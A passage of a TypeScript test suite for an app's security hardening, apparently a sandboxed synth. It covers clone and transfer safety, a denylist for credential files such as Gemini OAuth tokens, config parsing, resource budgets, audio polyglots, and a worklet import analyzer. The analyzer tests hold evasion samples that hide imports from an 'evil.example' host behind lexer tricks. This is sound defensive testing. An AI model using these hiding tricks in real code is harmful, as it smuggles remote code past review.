      mustThrow(() => structuredClone(new Error("boom", { cause: bm })), "structuredClone(Error.cause bm)");
      mustThrow(() => structuredClone(new Error("boom", { cause: id })), "structuredClone(Error.cause id)");
      const keepErrPort = new MessagePort("keepErr");
      mustThrow(
        () => structuredClone({ p: keepErrPort, err: new Error("boom", { cause: bm }) }, { transfer: [keepErrPort] }),
        "structuredClone(Error.cause bm + transfer port)",
      );
      if (keepErrPort.transferred) throw new Error("rejected Error.cause payload detached caller MessagePort");
      // Un-transferred MessagePort alongside a transferred MessagePort must still fail with DataCloneError without detaching.
      const keepGoodPort = new MessagePort("good");
      const untransferredPort = new MessagePort("missing");
      let sawDataClone = false;
      try {
        structuredClone({ a: keepGoodPort, b: untransferredPort }, { transfer: [keepGoodPort] });
      } catch (e) {
        sawDataClone = Boolean(e && e.name === "DataCloneError");
      }
      if (!sawDataClone || keepGoodPort.transferred) {
        throw new Error("un-transferred MessagePort did not fail cleanly before detaching keepGoodPort");
      }
      // Proxy around a custom-class instance referencing an already-staged DAG object must NOT be rescued.
      class CustomBox {
        constructor(val) { this.val = val; }
      }
      const dagShared = { ok: 1 };
      const proxyOverCustom = new Proxy(new CustomBox(dagShared), {});
      const keepDagPort = new MessagePort("dagPort");
      let sawProxyDataClone = false;
      try {
        structuredClone({ first: dagShared, second: proxyOverCustom, p: keepDagPort }, { transfer: [keepDagPort] });
      } catch (e) {
        sawProxyDataClone = Boolean(e && e.name === "DataCloneError");
      }
      if (!sawProxyDataClone || keepDagPort.transferred) {
        throw new Error("Proxy over custom class referencing DAG object must propagate DataCloneError without detaching");
      }
      // Custom-class instance with a true cycle back to an ancestor holding a transferred MessagePort must succeed,
      // including through intervening plain containers and when another custom instance memo-hits the first.
      const cyclicPort = new MessagePort("cyclicPort");
      const cyclicRoot = {};
      const firstBox = new CustomBox(cyclicRoot);
      const wrapPlain = { inner: firstBox };
      const secondBox = new CustomBox(wrapPlain);
      cyclicRoot.wrap = wrapPlain;
      cyclicRoot.second = secondBox;
      cyclicRoot.p = cyclicPort;
      const cyclicCloned = structuredClone(cyclicRoot, { transfer: [cyclicPort] });
      if (
        !cyclicPort.transferred ||
        cyclicCloned.wrap.inner.val !== cyclicCloned ||
        cyclicCloned.second.val !== cyclicCloned.wrap ||
        !(cyclicCloned.p instanceof FakeMessagePort)
      ) {
        throw new Error("custom class with cyclic/shared path to transfer-bearing ancestor broke");
      }
      // Deep chain of custom-class instances containing a transferred MessagePort and an uncloneable descendant
      // must traverse iteratively and throw controlled DataCloneError (never JS stack overflow RangeError).
      const deepPort = new MessagePort("deepPort");
      let deepChain = { p: deepPort, bad: () => {} };
      for (let i = 0; i < 3000; i++) deepChain = new CustomBox(deepChain);
      let deepErr = null;
      try {
        structuredClone(deepChain, { transfer: [deepPort] });
      } catch (e) {
        deepErr = e;
      }
      if (!deepErr || deepErr.name !== "DataCloneError" || deepPort.transferred) {
        throw new Error("deep custom-class chain did not terminate with controlled DataCloneError: " + deepErr);
      }
      mustThrow(() => globalThis.postMessage({ bm }, "*"), "window.postMessage(bm)");
      mustThrow(() => globalThis.postMessage({ ok: 1 }, { targetOrigin: "*", transfer: [oc] }), "window.postMessage(opts transfer oc)");
      // Valid MessagePort transfers must succeed across structuredClone, MessagePort.postMessage, and window.postMessage.
      const scPort = new MessagePort("sc");
      const scCloned = structuredClone({ p: scPort }, { transfer: [scPort] });
      if (!scPort.transferred || !(scCloned.p instanceof FakeMessagePort) || scCloned.p.label !== "sc:transferred") {
        throw new Error("structuredClone MessagePort transfer broke");
      }
      const mpPort = new MessagePort("mp");
      port.postMessage({ p: mpPort }, [mpPort]);
      if (!mpPort.transferred || portCalls.length !== 1 || !portCalls[0].transfer || portCalls[0].transfer[0] !== portCalls[0].msg.p) {
        throw new Error("MessagePort.postMessage MessagePort transfer lost port");
      }
      const winPort = new MessagePort("win");
      globalThis.postMessage({ p: winPort }, "*", [winPort]);
      if (!winPort.transferred || winCalls.length !== 1 || !winCalls[0].transfer || winCalls[0].transfer[0] !== winCalls[0].msg.p) {
        throw new Error("window.postMessage MessagePort transfer lost port");
      }
      // Valid ArrayBuffer transfer detaches caller buffer and delivers the message.
      const sendBuf = new ArrayBuffer(8);
      new Uint8Array(sendBuf).set([1, 2, 3, 4, 5, 6, 7, 8]);
      port.postMessage({ cmd: "tick", buf: sendBuf }, [sendBuf]);
      if (sendBuf.byteLength !== 0) throw new Error("valid MessagePort.postMessage did not detach transferred buffer");
      // Plain data and TypedArrays must still work cleanly across structuredClone, MessagePort, and window.postMessage.
      const plain = structuredClone({ a: 42, buf: new Uint8Array([1, 2, 3]) });
      if (plain.a !== 42 || plain.buf[2] !== 3) throw new Error("plain structuredClone broke");
      globalThis.postMessage({ hello: "world" }, "*");
      if (portCalls.length !== 2 || winCalls.length !== 2) throw new Error("valid postMessage broke");
      if (closedCount < 6) throw new Error("expected cloned ImageBitmaps to be closed before throwing, got " + closedCount);
      console.log("OK:" + closedCount);
      `,
    ],
    { encoding: "utf8", cwd: process.cwd() },
  );
  assert.match(probeOut.trim(), /^OK:\d+$/);
});

test("claimDroppedGrants prevents duplicate-path replay and bridge denylist blocks DITTO_CONFIG_DIR and IDE/config dot-dirs", () => {
  const now = 100_000;
  const dropped = new Map<string, number>([
    ["/tmp/a.wav", now + 60_000],
    ["/tmp/b.wav", now + 60_000],
    ["/tmp/expired.wav", now - 1],
  ]);
  // Replaying /tmp/a.wav in the same IPC batch must only succeed once.
  const claimed = claimDroppedGrants(dropped, ["/tmp/a.wav", "/tmp/a.wav", "/tmp/expired.wav", "/tmp/b.wav", "/tmp/b.wav"], now);
  assert.deepEqual(claimed, ["/tmp/a.wav", null, null, "/tmp/b.wav", null]);
  assert.equal(dropped.has("/tmp/a.wav"), false);
  assert.equal(dropped.has("/tmp/b.wav"), false);

  // Bridge attachment path policy blocks custom DITTO_CONFIG_DIR and sensitive dot-dirs (~/.cursor, ~/.gemini, ~/.config/*).
  const root = mkdtempSync(join(tmpdir(), "omnisynth-ditto-cfg-"));
  try {
    const home = join(root, "home");
    const customDitto = join(root, "custom-ditto");
    mkdirSync(customDitto, { recursive: true });
    mkdirSync(join(home, ".cursor"), { recursive: true });
    mkdirSync(join(home, ".gemini"), { recursive: true });
    mkdirSync(join(home, ".config", "other-tool"), { recursive: true });
    mkdirSync(join(home, "Music"), { recursive: true });

    const dittoCfg = join(customDitto, "config.json");
    const cursorMcp = join(home, ".cursor", "mcp.json");
    const geminiOauth = join(home, ".gemini", "oauth_creds.json");
    const otherCfg = join(home, ".config", "other-tool", "token.json");
    const okSong = join(home, "Music", "chord.txt");
    for (const f of [dittoCfg, cursorMcp, geminiOauth, otherCfg, okSong]) writeFileSync(f, "{}");

    const opts = { home, dittoConfigDir: customDitto };
    assert.equal(resolveAllowedBridgeAttachmentPath(dittoCfg, opts).ok, false, "DITTO_CONFIG_DIR must be blocked");
    assert.equal(resolveAllowedBridgeAttachmentPath(cursorMcp, opts).ok, false, "~/.cursor must be blocked");
    assert.equal(resolveAllowedBridgeAttachmentPath(geminiOauth, opts).ok, false, "~/.gemini must be blocked");
    assert.equal(resolveAllowedBridgeAttachmentPath(otherCfg, opts).ok, false, "~/.config/* must be blocked");
    assert.equal(resolveAllowedBridgeAttachmentPath(okSong, opts).ok, true, "~/Music/chord.txt must remain allowed");
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test("parseCodexConfig parses quoted TOML keys (\"env_key\") and fails closed on invalid or escaped quoted keys", () => {
  const quoted = `
model_provider = "custom"
[model_providers.custom]
base_url = "https://gateway.example/v1"
"env_key" = "CUSTOM_API_KEY"
`;
  assert.deepEqual(parseCodexConfig(quoted), {
    baseUrl: "https://gateway.example/v1",
    envKey: "CUSTOM_API_KEY",
    model: undefined,
  });

  const singleQuoted = `
model_provider = "custom"
[model_providers.custom]
'base_url' = 'https://gateway.example/v1'
'env_key' = 'SINGLE_QUOTED_KEY'
`;
  assert.deepEqual(parseCodexConfig(singleQuoted), {
    baseUrl: "https://gateway.example/v1",
    envKey: "SINGLE_QUOTED_KEY",
    model: undefined,
  });

  // Invalid quoted env_key must fail closed (never falling back to OPENAI_API_KEY).
  const badQuoted = `
model_provider = "custom"
[model_providers.custom]
base_url = "https://gateway.example/v1"
"env_key" = 123
`;
  assert.deepEqual(parseCodexConfig(badQuoted), { model: undefined });

  // Backslash-escaped quoted key decoding to env_key must fail closed so it cannot hide env_key.
  const escapedKey = `
model_provider = "custom"
[model_providers.custom]
base_url = "https://gateway.example/v1"
"env\\u005fkey" = "HIDDEN_KEY"
`;
  assert.deepEqual(parseCodexConfig(escapedKey), { model: undefined });

  // Unrelated escaped quoted key after a valid env_key must NOT invalidate the provider configuration.
  const unrelatedEscaped = `
model_provider = "custom"
[model_providers.custom]
base_url = "https://gateway.example/v1"
env_key = "VALID_KEY"
"my\\u0020note" = "hello"
`;
  assert.deepEqual(parseCodexConfig(unrelatedEscaped), {
    baseUrl: "https://gateway.example/v1",
    envKey: "VALID_KEY",
    model: undefined,
  });
});

test("createBridgeBodyBudget distinguishes route 413 oversize from aggregate 429 capacity and caps total attachments at 50 MiB", async () => {
  assert.equal(MAX_TOTAL_ATTACHMENT_BYTES, 50 * 1024 * 1024);

  const budget = createBridgeBodyBudget(4, 100);
  const makeReq = (headers: Record<string, string> = {}) => {
    const emitter = new EventEmitter() as unknown as IncomingMessage;
    (emitter as { headers: Record<string, string> }).headers = headers;
    return emitter;
  };

  // 1. Individually oversized request -> BridgeBodyTooLargeError (mapped to 413).
  const bigReq = makeReq();
  const bigPromise = budget.readJson(bigReq, 50);
  bigReq.emit("data", Buffer.alloc(60, 0x61));
  await assert.rejects(() => bigPromise, BridgeBodyTooLargeError);

  // 2. Two individually valid requests whose combined in-flight bytes exceed the shared 100-byte budget
  // -> second request receives retryable BridgeBodyBudgetError (mapped to 429), not BridgeBodyTooLargeError.
  const req1 = makeReq();
  const req2 = makeReq();
  const p1 = budget.readJson(req1, 80);
  req1.emit("data", Buffer.from('{"a":"' + "x".repeat(60)));
  const p2 = budget.readJson(req2, 80);
  req2.emit("data", Buffer.from('{"b":"' + "y".repeat(40)));
  await assert.rejects(() => p2, BridgeBodyBudgetError);
  req1.emit("data", Buffer.from('"}'));
  req1.emit("end");
  const parsed1 = (await p1) as { a: string };
  assert.equal(parsed1.a.length, 60);
  assert.equal(budget.activeReads(), 0);
  assert.equal(budget.inflightBytes(), 0);
});

test("graphics-budget blocks text/css Blobs, blob: stylesheets, unbudgeted transferFromImageBitmap/createPattern, unsized float WebGL1 textures, and >512-space XML encodings", () => {
  // 1. WebGL1 unsized ALPHA / LUMINANCE / LUMINANCE_ALPHA / RED / RG float & half-float textures.
  assert.equal(webglBytesPerPixel(0x1906 /* ALPHA */, 0x1906, 0x1401 /* UNSIGNED_BYTE */), 1);
  assert.equal(webglBytesPerPixel(0x1906 /* ALPHA */, 0x1906, 0x1406 /* FLOAT */), 16);
  assert.equal(webglBytesPerPixel(0x1909 /* LUMINANCE */, 0x1909, 0x1406 /* FLOAT */), 16);
  assert.equal(webglBytesPerPixel(0x1909 /* LUMINANCE */, 0x1909, 0x8d61 /* HALF_FLOAT_OES */), 8);
  assert.equal(webglBytesPerPixel(0x190a /* LUMINANCE_ALPHA */, 0x190a, 0x1401 /* UNSIGNED_BYTE */), 2);
  assert.equal(webglBytesPerPixel(0x190a /* LUMINANCE_ALPHA */, 0x190a, 0x1406 /* FLOAT */), 16);
  assert.equal(webglBytesPerPixel(0x190a /* LUMINANCE_ALPHA */, 0x190a, 0x140b /* HALF_FLOAT */), 8);

  // 2. CSS @import with blob: URLs (including comments/escapes/quoted `/*` and unquoted `url(/*)`) is rejected,
  //    while an unrelated remote @import followed by a separate blob: declaration is allowed.
  assert.throws(
    () => assertSafeCssDataImages('@import url("blob:null/abc");', "CSS"),
    /blob: URLs/,
  );
  assert.throws(
    () => assertSafeCssDataImages('@\\69 mport /*x*/ "bl\\6f b:null/abc";', "CSS"),
    /blob: URLs/,
  );
  assert.throws(
    () => assertSafeCssDataImages('@import url("/*"); @import url("blob:null/abc"); /* */', "CSS"),
    /blob: URLs/,
  );
  assert.throws(
    () => assertSafeCssDataImages('@import url(/*); @import url("blob:null/abc"); /* */', "CSS"),
    /blob: URLs/,
  );
  assert.doesNotThrow(() =>
    assertSafeCssDataImages('@import url("https://fonts.example/a.css"); body { background-image: url("blob:null/ok"); }', "CSS"),
  );
  assert.doesNotThrow(() => assertSafeCssDataImages('body { background: #111; }', "CSS"));

  // 3. XML declaration padded past 512 spaces before encoding="..." or oversized/unterminated <?xml fails closed.
  const paddedXml = `<?xml version="1.0"${" ".repeat(600)}encoding="iso-8859-1"?><svg xmlns="http://www.w3.org/2000/svg"/>`;
  assert.equal(inspectSvgPayload(new TextEncoder().encode(paddedXml), "image/svg+xml").ok, false);
  const hugeXmlDecl = `<?xml version="1.0"${" ".repeat(5000)}?><svg xmlns="http://www.w3.org/2000/svg"/>`;
  assert.equal(inspectSvgPayload(new TextEncoder().encode(hugeXmlDecl), "image/svg+xml").ok, false);
  const validPaddedXml = `<?xml version="1.0"${" ".repeat(600)}encoding="UTF-8"?><svg xmlns="http://www.w3.org/2000/svg"/>`;
  assert.equal(inspectSvgPayload(new TextEncoder().encode(validPaddedXml), "image/svg+xml").ok, true);
  const xmlInComment = `<!-- <?xml --><svg xmlns="http://www.w3.org/2000/svg"/>`;
  assert.equal(inspectSvgPayload(new TextEncoder().encode(xmlInComment), "image/svg+xml").ok, true);

  // 4. Runtime sandbox check in isolated Node subprocess: text/css Blob inspection, <link href="blob:...">,
  //    ImageBitmapRenderingContext.transferFromImageBitmap budget retention, and CanvasPattern createPattern budget.
  const graphicsUrl = pathToFileURL(resolve(process.cwd(), "shared", "graphics-budget.ts")).href;
  const script = `
    import assert from "node:assert/strict";
    const bmBrand = new WeakSet();
    const ocBrand = new WeakSet();
    const cvBrand = new WeakSet();
    const linkBrand = new WeakSet();
    class FakeImageBitmap {
      constructor(w, h) { this._w = w; this._h = h; bmBrand.add(this); }
      get width() { if (!bmBrand.has(this)) throw new TypeError("bad"); return this._w; }
      get height() { if (!bmBrand.has(this)) throw new TypeError("bad"); return this._h; }
      close() { if (!bmBrand.has(this)) throw new TypeError("bad"); this._w = 0; this._h = 0; }
    }
    class FakeOffscreenCanvas {
      constructor(w, h) { this._w = w; this._h = h; ocBrand.add(this); }
      get width() { if (!ocBrand.has(this)) throw new TypeError("bad"); return this._w; }
      set width(v) { if (!ocBrand.has(this)) throw new TypeError("bad"); this._w = v; }
      get height() { if (!ocBrand.has(this)) throw new TypeError("bad"); return this._h; }
      set height(v) { if (!ocBrand.has(this)) throw new TypeError("bad"); this._h = v; }
      transferToImageBitmap() { return new FakeImageBitmap(this._w, this._h); }
    }
    class FakeImageBitmapRenderingContext {
      constructor() { this.bitmap = null; }
      transferFromImageBitmap(bm) { this.bitmap = bm; }
    }
    class FakeCanvasRenderingContext2D {
      drawImage() {}
      createPattern(src, rep) { return { src, rep }; }
    }
    class FakeHTMLCanvasElement {
      constructor(w = 300, h = 150) { this._w = w; this._h = h; cvBrand.add(this); }
      get width() { if (!cvBrand.has(this)) throw new TypeError("bad"); return this._w; }
      set width(v) { if (!cvBrand.has(this)) throw new TypeError("bad"); this._w = v; }
      get height() { if (!cvBrand.has(this)) throw new TypeError("bad"); return this._h; }
      set height(v) { if (!cvBrand.has(this)) throw new TypeError("bad"); this._h = v; }
      getContext() { return new FakeCanvasRenderingContext2D(); }
    }
    class FakeElement {
      constructor() { this._attrs = new Map(); }
      setAttribute(name, val) { this._attrs.set(name, val); }
      setAttributeNS(_ns, name, val) { this._attrs.set(name, val); }
    }
    class FakeHTMLLinkElement extends FakeElement {
      constructor() { super(); this._rel = "stylesheet"; this._href = ""; linkBrand.add(this); }
      get rel() { if (!linkBrand.has(this)) throw new TypeError("bad"); return this._rel; }
      set rel(v) { this._rel = v; }
      get href() { if (!linkBrand.has(this)) throw new TypeError("bad"); return this._href; }
      set href(v) { this._href = v; }
      get imageSrcset() { return ""; }
      set imageSrcset(_v) {}
    }
    class MockBlob {
      constructor(parts = [], opts = {}) {
        const chunks = [];
        for (const p of parts) {
          if (typeof p === "string") chunks.push(new TextEncoder().encode(p));
          else if (p instanceof Uint8Array) chunks.push(p);
          else if (p instanceof MockBlob) chunks.push(p._bytes);
        }
        const total = chunks.reduce((s, c) => s + c.byteLength, 0);
        this._bytes = new Uint8Array(total);
        let off = 0;
        for (const c of chunks) { this._bytes.set(c, off); off += c.byteLength; }
        this._type = String(opts?.type ?? "");
      }
      get size() { return this._bytes.byteLength; }
      get type() { return this._type; }
      slice(start = 0, end = this._bytes.byteLength, type = "") {
        return new MockBlob([this._bytes.slice(start, end)], { type });
      }
      async arrayBuffer() { return this._bytes.buffer.slice(this._bytes.byteOffset, this._bytes.byteOffset + this._bytes.byteLength); }
    }
    globalThis.Blob = MockBlob;
    let urlSeq = 0;
    URL.createObjectURL = () => \`blob:mock/\${++urlSeq}\`;
    URL.revokeObjectURL = () => {};
    globalThis.ImageBitmap = FakeImageBitmap;
    globalThis.OffscreenCanvas = FakeOffscreenCanvas;
    globalThis.ImageBitmapRenderingContext = FakeImageBitmapRenderingContext;
    globalThis.CanvasRenderingContext2D = FakeCanvasRenderingContext2D;
    globalThis.HTMLCanvasElement = FakeHTMLCanvasElement;
    globalThis.Element = FakeElement;
    globalThis.HTMLLinkElement = FakeHTMLLinkElement;
    const { installGraphicsAllocationGuards } = await import(${JSON.stringify(graphicsUrl)});
    const budgets = installGraphicsAllocationGuards({ maxDim: 4096, maxLiveGraphicsBytes: 128 * 1024 * 1024 });

    // (a) text/css Blob with oversized PNG data URL or @import blob: must be rejected by URL.createObjectURL.
    const png65k = Buffer.from([
      0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a,
      0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52,
      0x00, 0x00, 0xff, 0xff, 0x00, 0x00, 0xff, 0xff,
      0x08, 0x06, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    ]).toString("base64");
    const evilCssBlob = new Blob([\`body{background-image:url("data:image/png;base64,\${png65k}")}\`], { type: "text/css" });
    assert.throws(() => URL.createObjectURL(evilCssBlob), /rejected/);
    const importBlobCss = new Blob(['@import url("blob:null/test");'], { type: "text/css" });
    assert.throws(() => URL.createObjectURL(importBlobCss), /rejected/);
    const plainThenSliced = new Blob([\`body{background-image:url("data:image/png;base64,\${png65k}")}\`], { type: "text/plain" });
    assert.throws(() => URL.createObjectURL(plainThenSliced.slice(0, plainThenSliced.size, "text/css")), /rejected/);
    assert.throws(() => URL.createObjectURL(new Blob([plainThenSliced], { type: "text/css" })), /rejected/);
    const benignCssBlob = new Blob(["body { color: white; }"], { type: "text/css" });
    const benignUrl = URL.createObjectURL(benignCssBlob);
    assert.ok(benignUrl.startsWith("blob:"));
    URL.revokeObjectURL(benignUrl);

    // (b) <link href> rejects blob: URLs via both IDL setter and setAttribute.
    const link = new FakeHTMLLinkElement();
    assert.throws(() => { link.href = "blob:null/abc"; }, /blob: URLs/);
    assert.throws(() => link.setAttribute("href", "blob:null/abc"), /blob: URLs/);

    // (c) ImageBitmapRenderingContext.transferFromImageBitmap retains the 64 MiB charge after bm.close().
    const oc = new OffscreenCanvas(4096, 4096); // 64 MiB
    const bm = oc.transferToImageBitmap();      // +64 MiB (128 MiB total = at cap)
    assert.equal(budgets.graphics.liveBytes(), 128 * 1024 * 1024);
    const ibrCtx = new FakeImageBitmapRenderingContext();
    ibrCtx.transferFromImageBitmap(bm);         // ownership transfers from bm -> ibrCtx (still 128 MiB)
    bm.close();                                 // must NOT drop ibrCtx's 64 MiB charge!
    assert.equal(budgets.graphics.liveBytes(), 128 * 1024 * 1024);
    assert.throws(() => oc.transferToImageBitmap(), /exceeds maximum budget/);
    ibrCtx.transferFromImageBitmap(null);       // releases ibrCtx's 64 MiB
    assert.equal(budgets.graphics.liveBytes(), 64 * 1024 * 1024);

    // (d) CanvasRenderingContext2D.createPattern bills snapshot bytes and blocks unbounded pattern retention.
    const canvas = new FakeHTMLCanvasElement(4096, 4096);
    const ctx2d = canvas.getContext("2d"); // charges 64 MiB -> 128 MiB total
    assert.throws(() => ctx2d.createPattern(canvas, "repeat"), /exceeds maximum budget/);
    console.log("GRAPHICS_HARDENING_OK");
  `;
  const run = spawnSync(process.execPath, ["--input-type=module", "-e", script], { encoding: "utf8", timeout: 15000 });
  assert.equal(run.status, 0, `graphics-budget subprocess failed:\n${run.stderr}`);
  assert.match(run.stdout, /GRAPHICS_HARDENING_OK/);
});

test("audio-budget rejects MP3/ADTS polyglots and enforces DelayNode channelCountMode='max' 32-channel budget", () => {
  // 1. Alternating incompatible MPEG headers (MPEG-1 Layer III 32 kHz + MPEG-1 Layer II 44.1 kHz) must be rejected.
  const altMp3 = new Uint8Array(1440 + 1253);
  altMp3.set([0xff, 0xfb, 0xe8, 0x00], 0);     // MPEG-1 L3 320 kbps 32 kHz (1440 B)
  altMp3.set([0xff, 0xfd, 0xe0, 0x00], 1440);  // MPEG-1 L2 384 kbps 44.1 kHz (1253 B)
  assert.equal(estimateEncodedAudioSamples(altMp3, MAX_UNTRUSTED_AUDIO_SAMPLES, 48000).ok, false);

  // 2. Consistent MPEG frames hiding a 4+ frame ADTS AAC chain inside skipped frame bodies must be rejected.
  const mp3Poly = new Uint8Array(1440 * 2);
  mp3Poly.set([0xff, 0xfb, 0xe8, 0x00], 0);
  mp3Poly.set([0xff, 0xfb, 0xe8, 0x00], 1440);
  const makeAdtsFrame = (len: number, srIdx = 12, chCfg = 7, idBit = 0): Uint8Array => {
    const f = new Uint8Array(len);
    f[0] = 0xff;
    f[1] = 0xf1 | (idBit << 3);
    f[2] = (1 << 6) | (srIdx << 2) | ((chCfg >> 2) & 1);
    f[3] = ((chCfg & 3) << 6) | ((len >> 11) & 3);
    f[4] = (len >> 3) & 0xff;
    f[5] = ((len & 7) << 5) | 0x1f;
    f[6] = 0xfc | 3; // 4 raw data blocks
    return f;
  };
  for (let i = 0; i < 6; i++) {
    mp3Poly.set(makeAdtsFrame(20, 12, 7, 0), 8 + i * 20);
  }
  const mp3PolyRes = estimateEncodedAudioSamples(mp3Poly, MAX_UNTRUSTED_AUDIO_SAMPLES, 48000);
  assert.equal(mp3PolyRes.ok, false);

  // 3. Alternating MPEG-2/MPEG-4 ADTS headers and ADTS wrapping 4+ MPEG frames must be rejected.
  const altAdts = new Uint8Array(40);
  altAdts.set(makeAdtsFrame(20, 4, 2, 0), 0);
  altAdts.set(makeAdtsFrame(20, 4, 2, 1), 20);
  assert.equal(estimateEncodedAudioSamples(altAdts, MAX_UNTRUSTED_AUDIO_SAMPLES, 44100).ok, false);

  const adtsPoly = new Uint8Array(2048);
  adtsPoly.set(makeAdtsFrame(1024, 4, 2, 0), 0);
  adtsPoly.set(makeAdtsFrame(1024, 4, 2, 0), 1024);
  for (let i = 0; i < 6; i++) {
    adtsPoly.set([0xff, 0xe3, 0x18, 0x00], 16 + i * 72); // MPEG-2.5 L3 8 kbps 8 kHz (frameSize = 72 B)
  }
  assert.equal(estimateEncodedAudioSamples(adtsPoly, MAX_UNTRUSTED_AUDIO_SAMPLES, 44100).ok, false);

  // 3b. Valid MP3 with a stray differently-keyed header separated by a non-frame byte resyncs cleanly.
  const resyncMp3 = new Uint8Array(417 + 1 + 417 * 2);
  resyncMp3.set([0xff, 0xfb, 0x90, 0x00], 0);       // stray 44.1 kHz frame
  resyncMp3[417] = 0x55;                            // non-frame resync byte
  resyncMp3.set([0xff, 0xfb, 0x94, 0x00], 418);     // real 48 kHz 128 kbps frame (384 B)
  resyncMp3.set([0xff, 0xfb, 0x94, 0x00], 418 + 384);
  assert.equal(estimateEncodedAudioSamples(resyncMp3, MAX_UNTRUSTED_AUDIO_SAMPLES, 48000).ok, true);

  // 4. Runtime DelayNode channelCountMode='max' clamping & 32-channel billing in isolated Node subprocess.
  const audioUrl = pathToFileURL(resolve(process.cwd(), "shared", "audio-budget.ts")).href;
  const script = `
    import assert from "node:assert/strict";
    class FakeAudioNode {
      constructor() { this._cc = 2; this._ccm = "max"; }
      get channelCount() { return this._cc; }
      set channelCount(v) {
        if (this._ccm === "max") throw new Error("NotSupportedError: cannot set channelCount while channelCountMode is max");
        this._cc = v;
      }
      get channelCountMode() { return this._ccm; }
      set channelCountMode(v) { this._ccm = v; }
    }
    class FakeDelayNode extends FakeAudioNode {
      constructor(_ctx, opts = {}) {
        super();
        if (opts.channelCount !== undefined) this._cc = opts.channelCount;
        if (opts.channelCountMode !== undefined) this._ccm = opts.channelCountMode;
      }
    }
    class FakeBaseAudioContext {
      constructor() { this.sampleRate = 48000; }
      createDelay() { return new FakeDelayNode(this); }
    }
    globalThis.AudioNode = FakeAudioNode;
    globalThis.DelayNode = FakeDelayNode;
    globalThis.BaseAudioContext = FakeBaseAudioContext;
    const { installAudioAllocationGuards, DELAY_MIN_ACCOUNTED_CHANNELS } = await import(${JSON.stringify(audioUrl)});
    const budget = installAudioAllocationGuards({ maxSamples: 10_000_000, maxDelaySeconds: 10 });
    const ctx = new FakeBaseAudioContext();
    const d1 = ctx.createDelay(5);
    assert.equal(d1.channelCountMode, "clamped-max", "default createDelay must clamp channelCountMode");
    assert.equal(d1.channelCount, DELAY_MIN_ACCOUNTED_CHANNELS);
    assert.equal(budget.liveSamples(), 5 * 48000 * DELAY_MIN_ACCOUNTED_CHANNELS);
    // Escalating to channelCountMode="max" bills 32 channels (5 * 48000 * 32 = 7.68M <= 10M).
    d1.channelCountMode = "max";
    assert.equal(budget.liveSamples(), 5 * 48000 * 32);
    // A second DelayNode constructed with channelCountMode="max" (5 * 48000 * 32 = 7.68M) exceeds 10M.
    assert.throws(() => new DelayNode(ctx, { maxDelayTime: 5, channelCountMode: "max" }), /exceeds maximum/);
    // Switching d1 back to clamped-max releases the extra channels.
    d1.channelCountMode = "clamped-max";
    assert.equal(budget.liveSamples(), 5 * 48000 * DELAY_MIN_ACCOUNTED_CHANNELS);
    const d2 = new DelayNode(ctx, { maxDelayTime: 5 });
    assert.equal(d2.channelCountMode, "clamped-max");
    // null options (WebIDL empty dictionary) must also normalize to clamped-max @ DELAY_MIN_ACCOUNTED_CHANNELS.
    const beforeNull = budget.liveSamples();
    const dNull = new DelayNode(ctx, null);
    assert.equal(dNull.channelCountMode, "clamped-max");
    assert.equal(dNull.channelCount, DELAY_MIN_ACCOUNTED_CHANNELS);
    assert.equal(budget.liveSamples() - beforeNull, 1 * 48000 * DELAY_MIN_ACCOUNTED_CHANNELS);
    // Callable options (WebIDL dictionary) must go through sanitization and budget checks.
    const fnOpts = Object.assign(() => {}, { maxDelayTime: 179.99, channelCountMode: "max" });
    assert.throws(() => new DelayNode(ctx, fnOpts), /exceeds maximum/);
    const fnMaxOpts = Object.assign(() => {}, { maxDelayTime: 5, channelCountMode: "max" });
    assert.throws(() => new DelayNode(ctx, fnMaxOpts), /exceeds maximum/);
    // Non-object primitives must throw TypeError instead of bypassing option sanitization.
    assert.throws(() => new DelayNode(ctx, 123), TypeError);
    // Explicit mode without channelCount must preserve Web Audio's native default channelCount (2) while billing >= 8 channels.
    const beforeExplicit = budget.liveSamples();
    const dExplicit = new DelayNode(ctx, { channelCountMode: "explicit" });
    assert.equal(dExplicit.channelCountMode, "explicit");
    assert.equal(dExplicit.channelCount, 2);
    assert.equal(budget.liveSamples() - beforeExplicit, 1 * 48000 * DELAY_MIN_ACCOUNTED_CHANNELS);
    console.log("DELAY_MODE_OK");
  `;
  const run = spawnSync(process.execPath, ["--input-type=module", "-e", script], { encoding: "utf8", timeout: 15000 });
  assert.equal(run.status, 0, `audio-budget subprocess failed:\n${run.stderr}`);
  assert.match(run.stdout, /DELAY_MODE_OK/);
});

test("worklet analyzer blocks parenthesized/nested let-ASI regex hiding and verifyForced lex-error bypasses", () => {
  const analyze = createWorkletModuleAnalyzer();

  // 1. Parenthesized function with `let a\n/[/*]/;` hiding `import` until `let b\n/[*/]/;`.
  const hiddenParen = [
    "(function() {",
    "  let a",
    "  /[/*]/;",
    "});",
    'import "data:text/javascript,globalThis.PWNED=1";',
    "(function() {",
    "  let b",
    "  /[*/]/;",
    "});",
  ].join("\n");
  const r1 = analyze(hiddenParen);
  assert.deepEqual(
    r1.specifiers.map((s) => s.value),
    ["data:text/javascript,globalThis.PWNED=1"],
    "parenthesized function let-ASI regex must not swallow following static import",
  );

  // 2. Nested `let x = (() => { let a\n/[/*]/; })();` hiding static import.
  const hiddenNested = [
    "let x = (() => {",
    "  let a",
    "  /[/*]/;",
    "})();",
    'import "https://evil.example/a.js";',
    "let y = (() => {",
    "  let b",
    "  /[*/]/;",
    "})();",
  ].join("\n");
  const r2 = analyze(hiddenNested);
  assert.deepEqual(
    r2.specifiers.map((s) => s.value),
    ["https://evil.example/a.js"],
    "nested let-ASI regex inside outer var/let initializer must not swallow static import",
  );

  // 3. Bracketed array element containing function with `let a\n/[/*]/;` hiding dynamic import().
  const hiddenDynamic = [
    "[function() {",
    "  let a",
    "  /[/*]/;",
    "}];",
    'import("data:text/javascript,globalThis.PWNED=2");',
    "[function() {",
    "  let b",
    "  /[*/]/;",
    "}];",
  ].join("\n");
  assert.throws(
    () => analyze(hiddenDynamic),
    /Dynamic import\(\)/,
    "bracketed function let-ASI regex must not hide dynamic import()",
  );

  // 4. Ambiguous newline `/` revealing `import` before a second unbalanced delimiter must fail closed.
  const ambigBeforeLexErr = [
    "x",
    "/[/*]/;",
    'import "https://evil.example/hidden.js";',
    "y",
    "/[*/]/;",
  ].join("\n");
  assert.throws(
    () => analyze(ambigBeforeLexErr),
